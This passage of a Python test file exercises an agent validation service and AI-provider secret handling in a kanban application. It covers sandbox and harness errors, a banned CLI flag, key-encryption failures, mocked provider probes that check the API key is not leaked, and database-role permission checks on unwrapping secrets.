    async def _seed_opener() -> AsyncIterator[AsyncSession]:
        async with asgi_app.state.session_factory.session(admin_rls_ctx) as sess:
            yield sess

    fake_cli = SimpleNamespace(
        id=uuid.uuid4(),
        workspace_id=wid,
        project_id=None,
        principal_id=uuid.uuid4(),
        slug="cli-sb-test",
        harness_kind="cli_pipe",
        provider_kind=None,
        model_id=None,
        cli_binary_allowlist_id="agy",
        cli_args_json=["-p"],
        remote_runner_pool_slug=None,
        system_instructions_md="",
        timeout_ms=5000,
    )
    svc_sb = val_svc_mod.AgentValidationService(
        cli_harness_factory=lambda _spec, _t: _SandboxFailHarness()
    )
    out_sb = await svc_sb.validate(fake_cli, session_opener=_seed_opener)
    assert out_sb.error_code == "SANDBOX_UNAVAILABLE_IN_STANDALONE"

    svc_def = val_svc_mod.AgentValidationService()
    fake_bad_harness = SimpleNamespace(**{**fake_cli.__dict__, "harness_kind": "wasm_unknown"})
    out_uh = await svc_def.validate(fake_bad_harness, session_opener=_seed_opener)
    assert out_uh.error_code == "UNSUPPORTED_HARNESS"

    fake_rr_banned = SimpleNamespace(
        **{
            **fake_cli.__dict__,
            "harness_kind": "remote_runner",
            "remote_runner_pool_slug": "pool-1",
            "cli_args_json": ["--yolo"],
        }
    )
    out_rr = await svc_def.validate(
        fake_rr_banned,
        session_opener=_seed_opener,
        initial_session=api_env.seed,
    )
    assert out_rr.error_code == "BANNED_CLI_FLAG"


def _assert_provider_builders() -> None:
    """Exercise _default_build_provider branches, cassette validation, and scrubbing helpers."""
    val_svc_mod = importlib.import_module("agent.validation.service")
    fixtures_mod = importlib.import_module("agent.testing.fixtures")
    build_provider = val_svc_mod._default_build_provider  # noqa: SLF001
    for kind, key in (
        ("ollama", None),
        ("openai", bytearray(b"sk-test")),
        ("gemini", bytearray(b"AQ.testtoken")),
        ("fixture", None),
    ):
        cfg = SimpleNamespace(
            provider_kind=kind,
            base_url="http://ollama.internal:11434" if kind == "ollama" else None,
            settings_json={"num_ctx": 4096} if kind == "ollama" else {},
            model_allowlist=["m"],
            residency_tier="local",
        )
        assert build_provider(cfg, key, 5000) is not None

    fix_cfg = SimpleNamespace(
        provider_kind="fixture", base_url=None, settings_json={}, model_allowlist=["m"]
    )
    assert build_provider(fix_cfg, None, 5000, default_cassette="missing.yaml") is not None
    inline_cas = fixtures_mod.Cassette.model_validate(
        {
            "cassette_version": 1,
            "matcher": {},
            "tool_script": [
                {
                    "call": {
                        "tool": "kanban_validation_ping",
                        "args": {"echo_nonce": "{{challenge_nonce}}", "probe_status": "ready"},
                    }
                }
            ],
        }
    )
    assert build_provider(fix_cfg, None, 5000, default_cassette=inline_cas) is not None
    with pytest.raises(ValueError, match="Unsupported provider_kind"):
        build_provider(
            SimpleNamespace(
                provider_kind="unknown", base_url=None, settings_json={}, model_allowlist=["m"]
            ),
            None,
            5000,
        )

    assert "token [REDACTED" in val_svc_mod._scrub("token kb_agt_val_supersecret12345")  # noqa: SLF001
    assert "custom" in val_svc_mod._remediation_for("UNKNOWN_XYZ", "custom")  # noqa: SLF001


@pytest.mark.asyncio
async def test_kan557_service_helpers_and_kek_branches(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
    as_principal: Callable[..., httpx.AsyncClient],
    validation_kek_env: None,
) -> None:
    """Exercise _default_build_provider, KEK errors, local OpenAI air-gap, and URL helpers."""
    del validation_kek_env
    ws_admin = await make_user("helper_branch_admin", workspace_role="WORKSPACE_ADMIN")
    del as_principal
    await _as_aal2(api_env, ws_admin)

    val_svc_mod = importlib.import_module("agent.validation.service")
    rls_ctx_mod = importlib.import_module("database.session")
    from kanban.security.envelope import StaticKekProvider  # noqa: PLC0415
    from kanban.security.keys import load_key_material  # noqa: PLC0415

    wid = api_env.workspace_id
    asgi_app: Any = api_env.client._transport.app  # type: ignore[attr-defined]  # noqa: SLF001
    ids = await _seed_policy_test_env(api_env, wid)

    async def _lan_resolver(_host: str, _port: int) -> list[str]:
        return ["10.0.0.5"]

    admin_rls_ctx = rls_ctx_mod.RLSContext(
        principal_id=ws_admin.id, workspace_id=wid, token_scopes=("admin:write",), aal_level=2
    )

    @contextlib.asynccontextmanager
    async def _seed_opener() -> AsyncIterator[AsyncSession]:
        async with asgi_app.state.session_factory.session(admin_rls_ctx) as sess:
            yield sess

    _assert_provider_builders()
    assert "Inspect agent" in val_svc_mod._remediation_for("UNKNOWN_XYZ", None)  # noqa: SLF001
    assert len(val_svc_mod._parse_allowed_cidrs({"allowed_ollama_cidrs": ["bad-cidr"]})) >= 1  # noqa: SLF001
    assert (
        val_svc_mod._extract_mcp_agent_url(None, "https://x.test/mcp/agent")  # noqa: SLF001
        == "https://x.test/mcp/agent"
    )
    assert (
        val_svc_mod._extract_mcp_agent_url(  # noqa: SLF001
            SimpleNamespace(settings=SimpleNamespace(public_base_url="https://pub.test/")), None
        )
        == "https://pub.test/mcp/agent"
    )

    # Local OpenAI under air-gap via app_state.key_material + settings.air_gap_mode
    await api_env.client.post(
        f"/api/v1/workspaces/{wid}/ai-providers",
        json={
            "provider_kind": "openai",
            "display_name": "Local vLLM OpenAI",
            "base_url": "http://vllm.internal:8000/v1",
            "model_allowlist": ["local-vllm-model"],
            "priority": 1,
            "api_key": "sk-local-vllm-key-1234567890",
            "is_enabled": True,
        },
    )
    ag_local_oa = (
        await api_env.client.post(
            f"/api/v1/workspaces/{wid}/agent-definitions",
            json={
                "slug": "guard-local-openai",
                "display_name": "Guard Local OpenAI",
                "harness_kind": "in_app_sdk",
                "provider_kind": "openai",
                "model_id": "local-vllm-model",
                "timeout_ms": 5000,
            },
        )
    ).json()["id"]

    class _FailToolProv:
        async def probe_tool_call(self, _req: object) -> object:
            return importlib.import_module("agent.providers.base").ToolProbeResult(
                tool_calls=(),
                aborted_early=False,
                total_latency_ms=1.0,
                prompt_tokens=1,
                completion_tokens=1,
            )

    svc_air = val_svc_mod.AgentValidationService(
        resolver=_lan_resolver, provider_factory=lambda _c, _k, _t: _FailToolProv()
    )
    app_state_mock = SimpleNamespace(
        settings=SimpleNamespace(air_gap_mode=True, public_base_url="https://kb.test"),
        key_material=load_key_material(),
        kek_provider=None,
        agent_runtime_session_factory=asgi_app.state.agent_runtime_session_factory,
    )
    async with _seed_opener() as rls_sess:
        caller_ctx = PrincipalContext(principal_id=ws_admin.id, workspace_id=wid, aal_level=2)
        ag_local_row = await AgentDefinitionService.get_by_ref(rls_sess, caller_ctx, ag_local_oa)
        ag_gem_row = await AgentDefinitionService.get_by_ref(rls_sess, caller_ctx, ids["ag_gem"])

    out_air = await svc_air.validate(
        ag_local_row, session_opener=_seed_opener, app_state=app_state_mock
    )
    assert out_air.error_code == "TOOL_NOT_CALLED"

    # ENVELOPE_INTEGRITY_ERROR with wrong KEK & PROVIDER_CONFIG_INVALID with NULL key columns
    svc_bad_kek = val_svc_mod.AgentValidationService(
        kek_provider=StaticKekProvider({"wrong-kid": b"x" * 32}, current="wrong-kid")
    )
    assert (
        await svc_bad_kek.validate(
            ag_gem_row, session_opener=_seed_opener, app_state=asgi_app.state
        )
    ).error_code == ("ENVELOPE_INTEGRITY_ERROR")

    await api_env.seed.execute(
        text(
            "UPDATE ai_provider_configs "
            "SET wrapped_api_key = NULL, api_key_nonce = NULL, wrapped_dek = NULL, dek_kid = NULL "
            "WHERE id = :cid"
        ),
        {"cid": uuid.UUID(ids["gem_prov_id"])},
    )
    await api_env.seed.commit()
    svc_default_check = val_svc_mod.AgentValidationService()
    assert (
        await svc_default_check.validate(
            ag_gem_row, session_opener=_seed_opener, app_state=asgi_app.state
        )
    ).error_code == "PROVIDER_CONFIG_INVALID"


@pytest.mark.asyncio
async def test_kan922_saved_provider_probe_test_connection_and_gate_worker_unwrap(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
    monkeypatch: pytest.MonkeyPatch,
    validation_kek_env: None,
) -> None:
    """E2E: saved probe-models, test-connection, and GateWorkerRunner unwrap via real role."""
    del validation_kek_env
    ws_admin = await make_user("kan922_e2e_admin", workspace_role="WORKSPACE_ADMIN")
    await _as_aal2(api_env, ws_admin)

    wid = api_env.workspace_id
    asgi_app: Any = api_env.client._transport.app  # type: ignore[attr-defined]  # noqa: SLF001
    secret_sf = asgi_app.state.agent_runtime_session_factory
    assert secret_sf is not None

    # Confirm the isolated runtime pool genuinely connects as kanban_agent_runtime
    async with secret_sf.engine.connect() as rt_conn:
        rt_user = (await rt_conn.execute(text("SELECT current_user"))).scalar_one()
    assert rt_user == "kanban_agent_runtime"

    raw_secret = "sk-kan922-live-unwrap-test-token-987654"
    prov_resp = await api_env.client.post(
        f"/api/v1/workspaces/{wid}/ai-providers",
        json={
            "provider_kind": "openai",
            "display_name": "KAN-922 Live Unwrap OpenAI",
            "base_url": "http://10.0.0.9:8000/v1",
            "model_allowlist": ["kan922-test-model"],
            "api_key": raw_secret,
            "is_enabled": True,
        },
    )
    assert prov_resp.status_code == 201, prov_resp.text
    provider_id = uuid.UUID(prov_resp.json()["id"])

    ai_cfg_mod = importlib.import_module("kanban.ai_config.service")
    import httpx as real_httpx  # noqa: PLC0415

    real_async_client = real_httpx.AsyncClient
    captured_auth_headers: list[str] = []

    def _mock_handler(request: real_httpx.Request) -> real_httpx.Response:
        captured_auth_headers.append(request.headers.get("authorization", ""))
        return real_httpx.Response(
            200,
            json={"data": [{"id": "kan922-test-model"}]},
        )

    def _transport_client(**kwargs: Any) -> real_httpx.AsyncClient:  # noqa: ANN401
        return real_async_client(transport=real_httpx.MockTransport(_mock_handler), **kwargs)

    async def _pin_lan(_host: str, _port: int, **_kwargs: object) -> str:
        return "10.0.0.9"

    monkeypatch.setattr(ai_cfg_mod, "resolve_and_pin", _pin_lan)
    monkeypatch.setattr(
        ai_cfg_mod,
        "httpx",
        SimpleNamespace(
            AsyncClient=_transport_client,
            Timeout=real_httpx.Timeout,
            ConnectError=real_httpx.ConnectError,
            TimeoutException=real_httpx.TimeoutException,
        ),
    )

    # 1. Saved provider probe-models unwraps via real public.ai_provider_secret(UUID)
    probe_resp = await api_env.client.post(
        f"/api/v1/workspaces/{wid}/ai-providers/{provider_id}/probe-models"
    )
    assert probe_resp.status_code == 200, probe_resp.text
    probe_body = probe_resp.json()
    assert probe_body["ok"] is True, probe_body
    assert "kan922-test-model" in probe_body["models"]
    assert raw_secret not in probe_resp.text

    # 2. Saved provider test-connection unwraps via real public.ai_provider_secret(UUID)
    conn_resp = await api_env.client.post(
        f"/api/v1/workspaces/{wid}/ai-providers/{provider_id}/test-connection"
    )
    assert conn_resp.status_code == 200, conn_resp.text
    conn_body = conn_resp.json()
    assert conn_body["ok"] is True, conn_body
    assert raw_secret not in conn_resp.text

    assert captured_auth_headers == [f"Bearer {raw_secret}", f"Bearer {raw_secret}"]

    # 3. GateWorkerRunner secret_session_factory unwraps real secret on kanban_agent_runtime
    await _assert_gate_worker_unwrap_and_app_rejection(
        asgi_app=asgi_app,
        ws_admin_id=ws_admin.id,
        wid=wid,
        provider_id=provider_id,
        raw_secret=raw_secret,
    )


async def _assert_gate_worker_unwrap_and_app_rejection(
    *,
    asgi_app: Any,  # noqa: ANN401
    ws_admin_id: uuid.UUID,
    wid: uuid.UUID,
    provider_id: uuid.UUID,
    raw_secret: str,
) -> None:
    """Assert GateWorkerRunner unwraps via kanban_agent_runtime and kanban_app is denied."""
    from sqlalchemy.exc import ProgrammingError  # noqa: PLC0415

    secret_sf = asgi_app.state.agent_runtime_session_factory

    ai_cfg_mod = importlib.import_module("kanban.ai_config.service")
    rls_ctx_mod = importlib.import_module("database.session")
    gate_runner_mod = importlib.import_module("agent.gates.runner")

    runner = gate_runner_mod.GateWorkerRunner(
        session_factory=asgi_app.state.session_factory,
        workspace_id=wid,
        admin_principal_id=ws_admin_id,
        secret_session_factory=secret_sf,
    )
    assert runner.secret_session_factory is secret_sf

    admin_rls_ctx = rls_ctx_mod.RLSContext(
        principal_id=ws_admin_id,
        workspace_id=wid,
        token_scopes=("session",),
        aal_level=2,
        read_only=True,
    )
    async with asgi_app.state.session_factory.session(admin_rls_ctx) as app_sess:
        cfg_svc = ai_cfg_mod.AIProviderConfigService(
            app_sess,
            secret_session_factory=runner.secret_session_factory,
        )
        unwrapped = await cfg_svc.unwrap_api_key(provider_id, rls_context=admin_rls_ctx)
        try:
            assert bytes(unwrapped) == raw_secret.encode("utf-8")
        finally:
            for idx in range(len(unwrapped)):
                unwrapped[idx] = 0

        # Negative check: kanban_app alone must be denied EXECUTE on ai_provider_secret
        app_only_svc = ai_cfg_mod.AIProviderConfigService(app_sess, secret_session_factory=None)
        with pytest.raises(ProgrammingError, match="permission denied for function"):
            await app_only_svc.unwrap_api_key(provider_id, rls_context=admin_rls_ctx)
